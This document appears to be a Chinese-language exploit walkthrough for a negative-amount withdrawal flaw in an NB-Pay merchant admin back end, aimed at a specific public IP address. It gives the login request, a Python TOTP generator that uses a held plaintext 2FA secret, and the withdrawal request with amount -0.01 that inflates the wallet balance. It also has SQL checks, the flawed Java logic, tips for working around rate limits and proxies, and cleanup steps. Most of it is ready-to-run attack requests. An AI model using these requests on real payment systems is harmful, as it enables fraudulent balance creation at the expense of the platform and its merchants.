# NB-Pay 8892 商户后台提现申请负值金额 → 钱包余额反增

## 前置
- 8892/tcp 可达（/merchant-admin）；商户账号可登录：登录口令 MD5+盐、32 位明文 google_secret（用于本地算 TOTP）
- 商户钱包已设置支付密码；商户主账号 state=0、角色具备 `system:order:transfer:save`
- 钱包余额可为任意值（含 0.00）

## 步骤 1 — 登录
```http
POST /merchant-admin/api/login/v1/login HTTP/1.1
Host: 34.92.225.127:8892
Content-Type: application/json

{"loginAccount":"<merchant>","passWord":"<明文口令>","verificationCode":"<google_secret 现算 TOTP>"}
```
```json
HTTP/1.1 200
{"code":200,"msg":"成功！","data":{"userId":"<uid>","roleId":"<rid>","walletId":"<wid>","authorization":"eyJ0eXAi..."}}
```

TOTP 现算（python）：
```python
import hmac, hashlib, struct, time, base64
def totp(secret):  # secret 为 Base32 明文
    key = base64.b32decode(secret)
    c = struct.pack('>Q', int(time.time()) // 30)
    h = hmac.new(key, c, hashlib.sha1).digest()
    o = h[-1] & 0x0f
    return '%06d' % ((struct.unpack('>I', h[o:o+4])[0] & 0x7fffffff) % 1000000)
```

## 步骤 2 — 负值提现申请
```http
POST /merchant-admin/api/withdraw/v1/apply HTTP/1.1
Host: 34.92.225.127:8892
Content-Type: application/json
Authorization: <步骤1 authorization>

{"paymentId":"<paymentId>","paymentPassword":"<支付密码>","userId":"<uid>",
 "verificationCode":"<新TOTP>","walletId":"<wid>","withdrawAmount":-0.01,"remark":"artx"}
```
```
HTTP/1.1 200
{"code":200,"msg":"成功！","data":null}
```

## 步骤 3 — 回读判据
```sql
SELECT wallet_balance FROM merchant_wallet_info WHERE wallet_id='<wid>';
-- 请求前 0.00 → 请求后 0.01（凭空增加）

SELECT order_number,withdraw_amount,withdraw_fee,account_change,review,state
FROM merchant_withdraw_info WHERE merchant_id='<uid>' ORDER BY create_time DESC LIMIT 1;
-- <TX...> | -0.01 | 0.00 | -0.01 | 1 | 0
-- account_change_record 无新增
```

## 根因
```java
// MerchantWithdrawInfoServiceImpl
withdrawFee = amount * 0.006;                 // 负额 → 负手续费
totalMoney  = amount + withdrawFee;
if (totalMoney > walletBalance) throw WITHDRAW_APPLY_ERROR;   // 只判上限，漏 amount<=0
accountChange = amount + withdrawFee;         // 负值
deductionBalance(walletId, walletBalance - accountChange);    // 余额 - 负数 = 加款
```

## 失败常见原因
- 回「提现金额错误」/参数异常 → 该部署已补正数下界校验
- 500ms/用户/URI 限流（LimitSubmitAnnotation）→ 串行 ≥3s
- 走平台代理被改写响应 → `--noproxy '*'` / `requests(trust_env=False)`
- TOTP 过期（30s 窗口）→ 每次请求前重算

## 复原
删除测试提现单、`wallet_balance` 改回原值、口令/支付密码 hash+salt 恢复原值、删除 redis token。